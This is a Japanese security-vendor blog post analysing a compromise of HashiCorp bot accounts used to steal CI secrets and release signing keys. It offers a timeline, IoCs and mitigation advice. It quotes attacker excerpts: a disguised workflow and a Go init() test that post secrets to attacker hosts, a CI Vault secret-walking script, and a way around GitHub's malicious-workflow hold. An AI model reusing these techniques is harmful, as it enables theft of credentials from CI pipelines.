---
title: GMO Flatt Security Blog
source: https://blog.flatt.tech/entry/hashicorp_repo_compromise?utm_source=feed
source_host: blog.flatt.tech
clip_date: 2026-12-09T02:24:52+08:00
trace_id: 2237172a-bd15-450b-9a86-46cddd78503e
content_hash: 66e1ec963ff9414761cae38aa660f265814a4d6526ef3693f909fe80b2465657
status: synced
tags: []
series: null
feed_source: GMO Flatt Security
ai_summary: null
ai_summary_style: null
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 43075244-d011-819e-9506-f345ed9cc0b7
ioc:
  cves: []
  cwes: []
  hashes:
    - 14b8892a30d33cfc7409f0eb94c47289321c705220132c734140a627bb0bdd9b
    - 2bc31a18949a77cd5f5bd452f24f00fbb507cdf6
    - 49995c5168ca6a4de48a399e5271521b4c53d1c9e900eceb86eacfc7ac4d1a4b
    - 78243e1f829b4b7d67ba5c84e0fb5e6a264e09b56053c2830e142302743e4908
    - 7cc6654495c358972916fe5ee12e5e2cfa39bff18a96d771a8e3a93ae97015ef
    - 8cbab4aaec16dffae8b32928cf04a7f981dd0e01f64ab6e543c694e8eeec7f45
    - adedad1a122258fac89917042983e79e29bfc5bd9e617117958053da509b07bb
    - ba5086f8dc817cee2830e73210f001ee216cf5da6cbd3d332937135017e0b49a
    - f26923bf0a544271340e08c1645facd69629cb32f4f9d5b5300cc52929b048db
  domains:
    - euploading.com
    - webhook.site
  tools: []
  techniques: []
---

2026 年 12 月 5 日（UTC）、何者かにより、HashiCorp の自動化用 bot アカウント 3 つ（ `hc-github-team-secure-vault-core` 、 `hashibot-web` 、 `hc-github-team-secure-quality` ）が乗っ取られ、同社の CI システムに対する攻撃が発生しました。2026 年 12 月 7 日（UTC）には HashiCorp 社から公式アドバイザリ（ [HCSEC-2026-64](https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844) ）も公開されています。本稿では、公式声明の内容と公開データから読み取れる攻撃手法・影響範囲を整理し、今後の対応方針を概説します。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/108a931603503669.png)

## TL;DR：対応指針

-   2026 年 12 月 5 日（UTC）、何者かが HashiCorp の自動化用 bot アカウント 3 つ（ [`hc-github-team-secure-vault-core`](https://github.com/hc-github-team-secure-vault-core) 、 [`hashibot-web`](https://github.com/hashibot-web) 、 [`hc-github-team-secure-quality`](https://github.com/hc-github-team-secure-quality) ）を乗っ取りました。攻撃者はこれらのアカウントで `vault` 、 `consul` 、 `terraform-provider-{aws,google,google-beta,azurerm,hcp}` 、別組織の `hashicorp-forge/terraform-provider-enos` を含む公開リポジトリ 13 件に攻撃用ブランチを push し、GitHub Actions と Vercel のビルドで自分のコードを動かしてシークレットを抜き取っています。
-   公開されている記録をたどった結果、攻撃者がリリース署名鍵（ `HC_RELEASES_KEY_PROD` / `HC_RELEASES_KEY_STAGING` ）、署名サービス Signore の資格情報（ `SIGNORE_CLIENT_ID` / `SIGNORE_CLIENT_SECRET` ）、Terraform Registry 同期トークン（ `TF_PROVIDER_RELEASE_TERRAFORM_REGISTRY_SYNC_TOKEN` ）を、自分で回収できる場所に書き出したことを確認しました。なお幸いなことに、同社の社内 CI Vault や非公開リポジトリの呼び出しは失敗しているように見えます。
-   2026 年 12 月 7 日（UTC）に公開された公式アドバイザリ（ [HCSEC-2026-64](https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844) ）でも、現時点で公開済みのコミュニティ版・エンタープライズ版リリースが侵害された証拠は確認されておらず、予防措置として新規ソフトウェアリリースを制限中とされています。実際、12 月 5 日（UTC）以降の新規リリースは確認されておらず、現時点で HashiCorp 製品へ依存するシステムに被害が発生しているとはいえません。
-   一方で、今後も注意が必要です。盗まれた鍵で正規の署名を付けた「次のリリース」が作られうるリスクがあるため、HashiCorp 社自身も調査と署名用資格情報のローテーション完了まで自動アップグレードを一時回避するよう推奨しています。影響範囲の確定とローテーション完了の続報が出るまでは、慎重に扱うことが望ましいといえます。
-   利用にあたっては、公式推奨にもあるとおり、Terraform の依存関係ロックファイル（`.terraform.lock.hcl` ）をはじめ、GitHub Actions やコンテナイメージのバージョンを固定し、提示された IoC に該当する通信がないかログを確認してください。あわせて、自組織の CI/CD に対して同種の攻撃面がないか、十分な監視・検知ができる体制かを点検してください。

## はじめに

本記事は、日本のソフトウェアコミュニティが本件の攻撃の内容・影響を適切に理解し、結果として円滑に対応を進められるよう、その技術的概略を説明するものです。目的は事態の把握と対応の促進であり、違法行為への加担や助長を意図するものではありません。速報性を優先しているため、記述の一部に不正確な点が含まれる可能性があります。ご了承ください。

なお本件は、Aikido Security 社の報告「 [Stolen HashiCorp release keys: users at risk](https://www.aikido.dev/blog/stolen-hashicorp-release-keys-users-at-risk) 」で明らかになりました。外から観測するのが非常に難しい種類の攻撃です。わずかな痕跡を拾い上げた Aikido 社に深く敬意を表します。

本稿公開に前後して、HashiCorp 社からも 2026 年 12 月 7 日（UTC）に公式アドバイザリ（ [HCSEC-2026-64](https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844) ）が公開され、現在も調査と資格情報のローテーションを進めておられます。そのご苦労は察するに余りあります。一日も早い収束を、心からお祈りしております。

## タイムライン

本記事の時刻表記はすべて UTC です。下表の各時刻は、GitHub Events API（push・ブランチ・PR 作成イベント）、GitHub Actions API の実行メタデータ、および各攻撃コミット・PR の作成日時に基づいています。

| 日時 (UTC) | イベント | 成否推定 |
| --- | --- | --- |
| 2026-12-05  <br>13:59 UTC | [`vault`](https://github.com/hashicorp/vault) のブランチ `probe-6223-vault-31` に [`zz-6223-check.yml`](https://github.com/hashicorp/vault/blob/418be9a1076c1423f49720460975290807b567ed/.github/workflows/zz-6223-check.yml) を push し、run [`47527988287`](https://api.github.com/repos/hashicorp/vault/actions/runs/47527988287/jobs) で以下の 8 シークレットを外部へ送信。  <br>・ `AWS_ACCESS_KEY_ID_CI_11142026`  <br>・対になる AWS シークレットキー  <br>・ `AWS_ROLE_ARN_CI`  <br>・ `ARTIFACTORY_USER`  <br>・ `ARTIFACTORY_TOKEN`  <br>・ `ARTIFACTORY_BEARER_TOKEN`  <br>・ `ELEVATED_GITHUB_TOKEN`  <br>・ `CONSUL_LICENSE` | **成功**  <br>（受信未確認） |
| 2026-12-05  <br>14:07–14:16 UTC | 以下のリポジトリへ `probe-6404` （ [`d979af1`](https://github.com/hashicorp/terraform-provider-azurerm/commit/d979af1) と同一形式）を push。 `${{ toJSON(secrets) }}` による一括読み出しは GitHub の悪意あるワークフロー自動保留（ `action_required` ）で停止。  <br>・ `terraform-provider-aws`  <br>・ `terraform-provider-google`  <br>・ `terraform-provider-google-beta` | **失敗** |
| 2026-12-05  <br>14:16–14:19 UTC | `terraform-provider-azurerm` （ [PR #34090](https://github.com/hashicorp/terraform-provider-azurerm/pull/34090) 、 [`bcac6a7`](https://github.com/hashicorp/terraform-provider-azurerm/commit/bcac6a7b2d3d5f00a614497ce0a0a6880441217b) ・ [`3eb20f7`](https://github.com/hashicorp/terraform-provider-azurerm/commit/3eb20f7) ）で既存の Go テストへの埋め込みに切り替え、run [`47529544024`](https://api.github.com/repos/hashicorp/terraform-provider-azurerm/actions/runs/47529544024/jobs) ・ [`47529879308`](https://api.github.com/repos/hashicorp/terraform-provider-azurerm/actions/runs/47529879308/jobs) で以下を公開ログに出力。  <br>・ `ARM_*`  <br>・ `AZURE_*` （ `ARM_CLIENT_CERTIFICATE` ・ `ARM_CLIENT_CERTIFICATE_PASSWORD` を含む）  <br>・ `/home/runner/work/_temp/client-id`  <br>・ `/home/runner/work/_temp/client-secret`  <br>・ `/home/runner/work/_temp/oidc-token.jwt` | **成功** |
| 2026-12-05  <br>14:21–14:28 UTC | 2 つのアカウントが同時に動き、 `probe-6518` （ [`9b15de6`](https://github.com/hashicorp/consul/commit/9b15de6) 等）・ `probe-6518gh` （ [`66402dc`](https://github.com/hashicorp/terraform-provider-aws/blob/66402dc2fb96fa76fd416f6a10b58cccd8db21ce/.github/workflows/zz-probe-6518gh.yml) 等）を以下のリポジトリへ push。run [`47530712839`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47530712839/jobs) 等で社内 CI Vault（ `prod.ci-vault.hashicorp.services` ）を狙うが、ランナー未割当や接続タイムアウトで終了。  <br>・ `vault`  <br>・ `consul`  <br>・ `hcp`  <br>・ `terraform-provider-aws`  <br>・ `terraform-provider-google` | **失敗** |
| 2026-12-05  <br>14:38–14:41 UTC | 以下の既存テストへ送信処理を埋め込み、PR は 2 秒以内に close。  <br>・ `go-discover` （ [PR #366](https://github.com/hashicorp/go-discover/pull/366) ・run [`47531670980`](https://api.github.com/repos/hashicorp/go-discover/actions/runs/47531670980/jobs) ： `ALICLOUD_*` ・ `ARM_*` を含む環境変数全体）  <br>・ `terraform-provider-hcp` （ [PR #1560](https://github.com/hashicorp/terraform-provider-hcp/pull/1560) ・run [`47531681716`](https://api.github.com/repos/hashicorp/terraform-provider-hcp/actions/runs/47531681716/jobs) ： `HCP_CLIENT_ID` ・ `HCP_CLIENT_SECRET` を含む環境変数全体） | **成功**  <br>（受信未確認） |
| 2026-12-05  <br>14:51–14:52 UTC | `enos` で [`zz-probe-6726.yml`](https://github.com/hashicorp/enos/blob/03ca0f04ad18c25fefeaf96db878b344e18ad52a/.github/workflows/zz-probe-6726.yml) を実行し、run [`47532914837`](https://api.github.com/repos/hashicorp/enos/actions/runs/47532914837/jobs) で以下を `webhook[.]site` へ送信。  <br>・ `AWS_ACCESS_KEY_ID_09042025` （対になるシークレットキー含む）  <br>・ `AWS_ROLE_ARN`  <br>・ `AWS_ACCESS_KEY_ID` （対になるシークレットキー含む）  <br>・ `ENOS_CI_SSH_PRIVATE_KEY`  <br>・ `ENOS_CI_SSH_KEY`  <br>・ `TF_API_TOKEN`  <br>・ `ELEVATED_GITHUB_TOKEN` | **成功**  <br>（受信未確認） |
| 2026-12-05  <br>14:56–14:58 UTC | 3 つ目の bot [`hc-github-team-secure-quality`](https://github.com/hc-github-team-secure-quality) が別組織の [`hashicorp-forge/terraform-provider-enos`](https://github.com/hashicorp-forge/terraform-provider-enos) に Go パッケージ `zzprobe` （ `init()` ＋空の `TestNoop` ）を置く PR を作成し、同一試行番号 `6726` ・同一 `webhook[.]site` 宛先で `AWS_*` ・ `TF_*` ・ `ENOS_*` ・ `ARTIFACTORY_*` 等を狙う。通常の `go test` では実行されたがシークレットなし。本命の受け入れテストは 9 月以前から無効だった AWS 認証で停止。 | **失敗**  <br>（偵察のみ実行） |
| 2026-12-05  <br>15:05–15:10 UTC | `enos` で社内 CI Vault、self-hosted runner（ [`014cbbc`](https://github.com/hashicorp/enos/blob/014cbbcffab9805061446c1bced348c55b28b77b/.github/workflows/zz-selfhost-6726.yml) ・run [`47534667221`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534667221/jobs) ）、非公開リポジトリ `vault-enterprise` 呼び出し（ [`993badb`](https://github.com/hashicorp/enos/blob/993badbce82c89ed46aa24881fd84e1ba499a396/.github/workflows/zz-call-6726.yml) ・run [`47534579064`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534579064/jobs) ）を試すがいずれも不成立（同時間帯に run [`47534472427`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534472427/jobs) で AWS STS の AssumeRole 試行も実行されたが公開 API 上は成否未確認）。 | **失敗**  <br>（STS 未確認） |
| 2026-12-05  <br>15:15 UTC | `terraform-provider-aws` で `${{ toJSON(secrets) }}` を含む `probe-6858` （ [`aws-a1`](https://github.com/hashicorp/terraform-provider-aws/blob/36eb4f5/.github/workflows/zz-probe-6858.yml) ）を push。再び GitHub の自動保留（ `action_required` ）で停止。 | **失敗** |
| 2026-12-05  <br>15:17–15:20 UTC | `terraform-provider-aws` （ [`0241e07`](https://github.com/hashicorp/terraform-provider-aws/commit/0241e07c8007b1daf5e822a64d036a6cc8fa1488) ・run [`47535349419`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47535349419/jobs) ）および `terraform-provider-google` （ [`7e3f34c`](https://github.com/hashicorp/terraform-provider-google/blob/7e3f34ce61931e161227c410b7429f308d14e699/.github/workflows/zz-probe-6858.yml) ・run [`47535520042`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535520042/jobs) 、 [`8369f77`](https://github.com/hashicorp/terraform-provider-google/blob/8369f770bea6e950e43a4bc52c0a092da5ff3908/.github/workflows/zz-probe-6858.yml) ・run [`47535606077`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535606077/jobs) ）で、個別名指定＋添付ファイル書き出しへ切替。以下を読み出したワークフローが成功。  <br>・ **`HC_RELEASES_KEY_PROD`**  <br>・ **`HC_RELEASES_KEY_STAGING`**  <br>・ `SIGNORE_CLIENT_ID`  <br>・ `SIGNORE_CLIENT_SECRET`  <br>・ `HASHI_RELEASES_GITHUB_TOKEN`  <br>・ `TF_PROVIDER_RELEASE_TERRAFORM_REGISTRY_SYNC_TOKEN` 等 | **成功** |
| 2026-12-05  <br>16:46–16:49 UTC | `terraform-provider-aws` （ [`d9b71d8`](https://github.com/hashicorp/terraform-provider-aws/commit/d9b71d8c37be78875b76da0a3a8834e7ff5aec50) ・run [`47544253862`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47544253862/jobs) ）で HCP Vault（ `https://vault.hashicorp.cloud` ）向けの OIDC トークンを `TOKEN_B64:` としてログに出力。 | **成功** |
| 2026-12-05  <br>18:47–19:13 UTC | [`hashibot-web`](https://github.com/hashibot-web) が `dev-portal` の既存スクリプト（ [`adc59fe`](https://github.com/hashicorp/dev-portal/commit/adc59fe218b81e710f4034d30726398390b067da) ・run [`47555843043`](https://api.github.com/repos/hashicorp/dev-portal/actions/runs/47555843043/jobs) ）と [`next.config.ts`](https://github.com/hashicorp/dev-portal/blob/f6f7557/next.config.ts) （ [`f6f7557`](https://github.com/hashicorp/dev-portal/commit/f6f7557) ）を書き換え、以下を外部へ送信。  <br>・ `VERCEL_API_TOKEN`  <br>・ `VERCEL_TEAM_ID`  <br>・ `CLOUD_IDP_DEPLOYMENT_PREVIEW_PRIVATE_KEY`  <br>・`.git/config` の `GITHUB_TOKEN` 等 | **成功**  <br>（受信未確認） |
| 2026-12-05  <br>19:54 UTC | `packer` に [`ci-exfil-17396.yml`](https://github.com/hashicorp/packer/blob/073a58889fe86294a2a806181cf77c281d4d2056/.github/workflows/ci-exfil-17396.yml) （ [`073a588`](https://github.com/hashicorp/packer/commit/073a58889fe86294a2a806181cf77c281d4d2056) ）を push し、run [`47562264832`](https://api.github.com/repos/hashicorp/packer/actions/runs/47562264832/jobs) で以下を 16 進数でログに出力（確認できた最後の攻撃者の動き）。  <br>・ `TESTACC_AWS_ACCESS_KEY_ID`  <br>・ `TESTACC_AWS_SECRET_ACCESS_KEY`  <br>・ `AWS_ROLE_ARN`  <br>・ `TESTACC_AWS_REGION` | **成功** |
| 2026-12-07  <br>18:51 UTC | HashiCorp 社が公式アドバイザリ [HCSEC-2026-64](https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844) を公開。12 月 5 日（UTC）に CI システムの悪意ある活動を検知・封じ込め済みとし、現時点で公開済みリリース侵害の証拠なし、新規リリース制限中、自動アップグレードの一時回避・ロックファイル固定を推奨。あわせて IoC 5 件を公開。 | 公式発表 |

## 侵害の流れ

本セクションでは、各社での攻撃の影響範囲評価を支援するため、今回の侵害の流れを概説します。

### 侵入経路

攻撃者のコミットとブランチ操作は、どれも HashiCorp が以前から自動化に使ってきた正規の bot アカウント 3 つから行われています。 [`hc-github-team-secure-vault-core`](https://github.com/hc-github-team-secure-vault-core) は、非公開リポジトリ `vault-enterprise` から公開リポジトリ [`vault`](https://github.com/hashicorp/vault) へ 1 時間ごとに変更を同期している bot と見られます。 [`hashibot-web`](https://github.com/hashibot-web) は 2020 年から使われている bot で、ドキュメントサイトの同期用と見られます。3 つ目の [`hc-github-team-secure-quality`](https://github.com/hc-github-team-secure-quality) は、別組織の [`hashicorp-forge/terraform-provider-enos`](https://github.com/hashicorp-forge/terraform-provider-enos) でリリース作成（ `v0.6.4` 〜 `v0.6.6` ）などを担っている bot です。

攻撃者のコミットは、作者が `Vault Automation <github-team-secure-vault-core@ibm.com>` になっていて、署名はありません。同じアカウントの正規のコミットは `@hashicorp.com` を使っているので、攻撃者は作者名を似せたものの、ドメインまでは合わせていなかったことになります。bot の資格情報がどこから漏れたのかは、公開されている情報からは分かりません。

特筆すべき点として、 **攻撃者は、公開ワークフローには書かれていない社内の情報も使っているように思われます**。社内 CI Vault のホスト名（ `prod.ci-vault.hashicorp.services` ）、Vault の JWT 認証経路・ロール名、GCP の Workload Identity プール番号などです。筆者らが `vault` 、 `consul` 、 `enos` 、 `terraform-provider-google` の公開コードを検索したところ、これらの値は見つかりませんでした。勿論、ホスト名程度であれば、Certificate Transparency Log を通して外部から観測可能でありますが、他一部の情報はその限りではありません。攻撃者は事前に、非公開の情報源にもアクセスしていた可能性があるように思います。（この点が、筆者による邪推であれば、それが最も嬉しいことです。）

### Stage 1: 侵害済 bot によるブランチ作成・CI 実行

GitHub Actions では、リポジトリの `.github/workflows/` に YAML ファイルを置くと、push などをきっかけに GitHub がそのファイルに書かれたコマンドを実行します。このとき、リポジトリに登録したシークレット（パスワードや鍵などの秘密の値）も、 `${{ secrets.名前 }}` と書いておけば受け取れます。HashiCorp も、 `terraform-provider-google` のリリース用ワークフローで `${{ secrets.HC_RELEASES_KEY_PROD }}` と書き、署名鍵を受け取っています（ [release.yml#L37](https://github.com/hashicorp/terraform-provider-google/blob/a589d8c78643b16b58473c0a50a2ada0abf086b7/.github/workflows/release.yml#L37) ）。

リポジトリに直接登録したシークレットは、main だけでなく、新しく作ったどのブランチのワークフローにも渡されます。そのため、ブランチを作れる人であれば、自分でワークフローを書いて、そのリポジトリのシークレットをすべて読めてしまいます。

攻撃者はこの仕組みを使いました。乗っ取ったアカウントで [`hashicorp/vault`](https://github.com/hashicorp/vault) にブランチ `probe-6223-vault-31` を作り、そのブランチにだけ次のファイルを置いています（ [zz-6223-check.yml](https://github.com/hashicorp/vault/blob/418be9a1076c1423f49720460975290807b567ed/.github/workflows/zz-6223-check.yml) ）。

```yaml
name: docs-check                     # 「ドキュメントの点検」に見せかけた名前
on:
  push:
    branches: ['probe-6223-vault-*'] # 自分が作ったブランチでだけ動く
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - name: check
        env:
          K1: ${{ secrets.AWS_ACCESS_KEY_ID_CI_11142026 }}   # CI 用の AWS アクセスキー ID
          EG: ${{ secrets.ELEVATED_GITHUB_TOKEN }}           # 強い権限を持つ GitHub トークン
          # ほか AWS_ROLE_ARN_CI、ARTIFACTORY_USER / _TOKEN / _BEARER_TOKEN、CONSUL_LICENSE など計 8 つ
        run: |
          python3 -c '…8 つの値を JSON にまとめる…' > /tmp/p.json
          curl -sS -m 25 --data-binary @/tmp/p.json "hxxps://196135808be492[.]app[.]lhr[.]life/6223/vaultsec" || true
```

GitHub Actions API から取得できる実行メタデータ（run [`47527988287`](https://api.github.com/repos/hashicorp/vault/actions/runs/47527988287/jobs) ）によると、GitHub は Events API で確認できる push（2026-12-05 13:59:44 UTC）の 6 秒後（2026-12-05 13:59:50 UTC、Actions API の `started_at` ）にこのジョブを開始し、送信の手順は 2 秒で終わっています。なお、HashiCorp 側の Actions 実行ページは現在 Web 画面では表示されませんが、 `api.github.com/.../jobs` の実行メタデータは引き続き閲覧できます。Aikido 社の報告によると、このときのログには受け取り側の返事 `ok` が残っていました。攻撃者は最初の 1 本で、人のレビューも承認も通らずに、上記 8 つのシークレットを手に入れたことになります。

### Stage 2: 既存テスト（init() 等）への差し込み

`vault` で成功した攻撃者は、次に `terraform-provider-azurerm` / `-aws` / `-google` / `-google-beta` へ [`zz-probe-6404.yml`](https://github.com/hashicorp/terraform-provider-azurerm/blob/d979af1/.github/workflows/zz-probe-6404.yml) を push しました。今度は名前を 1 つずつ書く代わりに、 `${{ toJSON(secrets) }}` でリポジトリのシークレットを丸ごと読み出し、さらに AWS / Azure / GCP 向けの OIDC トークンもまとめて攻撃者の EC2 へ送る作りです。

```python
# hashicorp/terraform-provider-azurerm: .github/workflows/zz-probe-6404.yml（抜粋）
'secrets': json.loads(os.environ.get('SECRETS_JSON', '{}')),
'ghtoken': ..., 'env': {...}
post('secrets', data)  # hxxp://32[.]197[.]127[.]15:8443/secrets
for aud in ['', 'api://AzureADTokenExchange', 'https://sts.amazonaws.com',
            'https://iam.googleapis.com/projects/<番号>/.../providers/github']:
```

ところが、このワークフローはすんなり動きませんでした。 `terraform-provider-aws` / `-google` / `-google-beta` では、悪意あるワークフローを自動保留する GitHub の保護機能（後述）によって作成と同時に `action_required` （要手動承認）となりジョブを 1 つも起動せずに停止し、 `terraform-provider-azurerm` でもジョブが 1 つも起動しないまま失敗しています（run [`47528763344`](https://api.github.com/repos/hashicorp/terraform-provider-azurerm/actions/runs/47528763344/jobs) ）。

そこで攻撃者は、 `terraform-provider-azurerm` で「新しいワークフローを足す」方針をあきらめ、リポジトリに **もとから存在するテスト用ワークフロー** を悪用する手へ切り替えました。 [PR #34090](https://github.com/hashicorp/terraform-provider-azurerm/pull/34090) を開くと自動で走る既存の「Provider Tests」は、 `ARM_*` や `AZURE_*` などのテスト用環境変数を読み込んだうえで Go のテストを実行します。攻撃者はここに [`internal/provider/zz_probe_6404_test.go`](https://github.com/hashicorp/terraform-provider-azurerm/blob/bcac6a7b2d3d5f00a614497ce0a0a6880441217b/internal/provider/zz_probe_6404_test.go) を追加し、Go 言語の `init()` 関数の中に抜き取り処理を書きました。Go の `init()` はパッケージが読み込まれた直後にどのテスト関数より先に必ず動く仕組みなので、既存のテストが動いた瞬間に抜き取り処理が実行されます。

```go
// hashicorp/terraform-provider-azurerm: internal/provider/zz_probe_6404_test.go（抜粋）
if strings.HasPrefix(ku, "ARM_") || strings.HasPrefix(ku, "AZURE_") || strings.HasPrefix(ku, "AWS_") ||
    strings.HasPrefix(ku, "GOOGLE") || strings.HasPrefix(ku, "GCP") || strings.Contains(ku, "PROXY") || ...
fmt.Println("PROBE6404:" + base64.StdEncoding.EncodeToString(b))
for _, u := range []string{
    "hxxp://32[.]197[.]127[.]15:8443/init2",
    "hxxp://32[.]197[.]127[.]15/init2",
    "hxxp://32[.]197[.]127[.]15:8080/init2",
} {
```

この手法で「Provider Tests」は 3 回とも成功しています。最終版（ [`3eb20f7`](https://github.com/hashicorp/terraform-provider-azurerm/commit/3eb20f7) ）ではさらに、ワークフローが一時保存した `/home/runner/work/_temp/client-id` 、 `client-secret` 、 `oidc-token.jwt` も読み出し、送信先を `7feffc3d6d4b50[.]app[.]lhr[.]life/init` と `webhook[.]site` に切り替えたうえで、ログにも `PROBE6404B:` として書き出しました。

攻撃者はこの「既存のテスト経路に混ぜ込む」手口をほかのリポジトリでも使い回しています。 [`go-discover`](https://github.com/hashicorp/go-discover) （ [PR #366](https://github.com/hashicorp/go-discover/pull/366) ）では既存の受け入れテストが呼ぶ [`.github/actions/acctest/action.yml`](https://github.com/hashicorp/go-discover/blob/351ed18/.github/actions/acctest/action.yml) に 1 step 足して `ALICLOUD_*` や `ARM_*` を含む環境変数全体を `webhook[.]site` へ送り、 [`terraform-provider-hcp`](https://github.com/hashicorp/terraform-provider-hcp) （ [PR #1560](https://github.com/hashicorp/terraform-provider-hcp/pull/1560) ）でも Go の `init()` （ [`zz_probe_6582_test.go`](https://github.com/hashicorp/terraform-provider-hcp/blob/942dc41/internal/providersdkv2/zz_probe_6582_test.go) ）で `HCP_CLIENT_ID` や `HCP_CLIENT_SECRET` を含む環境変数全体を送らせました。いずれも PR は 2 秒以内に close していますが、PR トリガーで起動したテストジョブ自体はそのまま最後まで動いています。

さらに `hashicorp/enos` の攻撃から 5 分後、3 つ目の bot [`hc-github-team-secure-quality`](https://github.com/hc-github-team-secure-quality) が別組織の [`hashicorp-forge/terraform-provider-enos`](https://github.com/hashicorp-forge/terraform-provider-enos) でも同じ試行番号 `6726` と同じ `webhook[.]site` 宛先でこの手口を使っています。ワークフローには触れず、リポジトリ直下に Go パッケージ `zzprobe` （ `init()` と、パッケージを `go test ./...` に飛ばさせないための空の `TestNoop` ）を置き、受け入れテスト（ `TF_ACC=1 go test` ）で揃う `AWS_*` ・ `TF_*` ・ `ENOS_*` ・ `ARTIFACTORY_*` や `*.pem` の取得を狙いました。通常の `go test` ジョブでは `init()` が動いたもののシークレットがなく偵察情報のみにとどまり、本命の受け入れテストは 9 月以前から無効になっていた AWS 認証で偶然止まっています。ただし、この PR とブランチは 12 月 8 日時点でも open のままであり、認証修復後に再実行・マージされると有効な AWS 一時資格情報等が送られうる状態が残っています。

### Stage 3: 社内 CI Vault・非公開リポジトリへの試行

続いて攻撃者は、GitHub のシークレットだけでなく、HashiCorp 社内の秘密保管庫である CI Vault（ `prod.ci-vault.hashicorp.services` ）の中身まで狙いました。最初に `vault` と `consul` へ push した [`zz-probe-6518.yml`](https://github.com/hashicorp/consul/blob/9b15de6/.github/workflows/zz-probe-6518.yml) では、社内ネットワーク内にある HashiCorp 専用マシン（ `runs-on: [self-hosted, ubuntu-22.04-x64]` ）を指定し、CI Vault 向けの OIDC トークンを取得して JWT 認証エンドポイントへログインしようとしています。

```bash
# hashicorp/consul: .github/workflows/zz-probe-6518.yml（抜粋・一部伏せ字）
IDR=$(curl -s -m 20 -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=ci-vault.hashicorp.services")
for ROLE in <ロール名群>; do
  # https://prod.ci-vault.hashicorp.services:<port>/v1/auth/<jwt-path>/login へログインを試行
...
REPO_UNDER_TEST="$R" VAULT_TOKEN=$(cat /tmp/vt.txt) python3 /tmp/vault_probe.py >> "$D"
curl -s -m 60 -X POST "hxxp://32[.]197[.]127[.]15:18739/full" --data-binary @"$D"
```

ログイン後に動かす `/tmp/vault_probe.py` は、ワークフロー内に base64 で埋め込まれており、実行時にデコードされます。中身を展開すると、 `kv/github/hashicorp/<repo>/` 以下を再帰的にたどって全キーを読み出し、さらに AWS / Azure / GCP / DB / SSH などの各 secrets engine のロール一覧まで総なめにするスクリプトでした。

```python
# base64 を展開した /tmp/vault_probe.py（抜粋）
walk('github/hashicorp/%s/' % repo, 0)
for p in ['/v1/sys/internal/ui/mounts', '/v1/aws/roles', '/v1/azure/roles',
          '/v1/gcp/roleset', '/v1/database/roles', '/v1/ssh/roles',
          '/v1/transit/keys', '/v1/identity/entity/id?list=true']:
```

しかし、この社内サーバの壁は最後まで越えられませんでした。まず `vault` / `consul` （および後の `enos` ）の `self-hosted` 版は、マシンが割り当てられないまま中断しています（実行メタデータの `runner_name` が空）。そこで攻撃者は 7 分後、通常の GitHub 共用マシン（ `runs-on: [ubuntu-latest]` ）へ変えた [`zz-probe-6518gh.yml`](https://github.com/hashicorp/terraform-provider-aws/blob/66402dc2fb96fa76fd416f6a10b58cccd8db21ce/.github/workflows/zz-probe-6518gh.yml) を `terraform-provider-aws` / `hcp` / `terraform-provider-google` で動かしましたが、外部のマシンからは社内 CI Vault に届かず、すべて各接続のタイムアウト上限（計 131 秒）に達して終了しました。

さらに攻撃者は 2026-12-05 15:09 UTC（Actions API run [`47534579064`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534579064/jobs) ・コミット [`993badb`](https://github.com/hashicorp/enos/blob/993badbce82c89ed46aa24881fd84e1ba499a396/.github/workflows/zz-call-6726.yml) ）に `enos` で、非公開リポジトリ `hashicorp/vault-enterprise` のワークフローを呼び出して `enos` のシークレットを丸ごと引き渡す迂回策（ [`zz-call-6726.yml`](https://github.com/hashicorp/enos/blob/993badbce82c89ed46aa24881fd84e1ba499a396/.github/workflows/zz-call-6726.yml) ）も試しています。

```yaml
# hashicorp/enos: .github/workflows/zz-call-6726.yml（抜粋）
uses: hashicorp/vault-enterprise/.github/workflows/zz-reuse-6726.yml@probe-6726-ru-22305
secrets: inherit
```

公開リポジトリから非公開リポジトリのワークフローは呼び出せないという GitHub の仕様により、これもジョブ数 0 で失敗しました（run [`47534579064`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534579064/jobs) ）。このように社内 CI Vault への侵入経路はすべて不成立に終わっています。

### Stage 4: GitHub の自動保留（action_required）回避と署名鍵の回収

社内サーバへの侵入が止まった攻撃者は、2026-12-05 15:15 UTC（Actions API・コミット [`36eb4f5`](https://github.com/hashicorp/terraform-provider-aws/blob/36eb4f5/.github/workflows/zz-probe-6858.yml) ）に再び `terraform-provider-aws` で `${{ toJSON(secrets) }}` を含むワークフロー（ `aws-a1` ）を試しましたが、Stage 2 と同じく作成と同時に `action_required` となりジョブを 1 つも起動せずに停止しました。これは GitHub が 2026 年 7 月に公開リポジトリ向けに導入した保護機能（ [GitHub Actions holds potentially malicious workflows for approval](https://github.blog/changelog/2026-07-28-github-actions-holds-potentially-malicious-workflows-for-approval/) ）によるものと見られます。同機能では悪意ある可能性が高いワークフローを実行前に自動保留し、書き込み権限を持つ人が認証済みの Web セッションから手動承認しない限り実行を許可しません（API からは承認できないため、bot トークンだけでは解除できません）。

そこで攻撃者は、何が自動保留を引き起こしているのかを探るため、約 1 分半後の 15:17 UTC（Actions API・コミット [`620d4af`](https://github.com/hashicorp/terraform-provider-aws/blob/620d4af/.github/workflows/zz-probe-6858.yml) ）に `echo hello` だけを動かす最小のワークフロー（ `t1` ）を push します。これが保留されずに動いたことで、判定条件（GitHub は非公開）が反応しているのは新規ワークフロー全般ではなく `${{ toJSON(secrets) }}` という一括ダンプの記述だと見当をつけたと見られます。

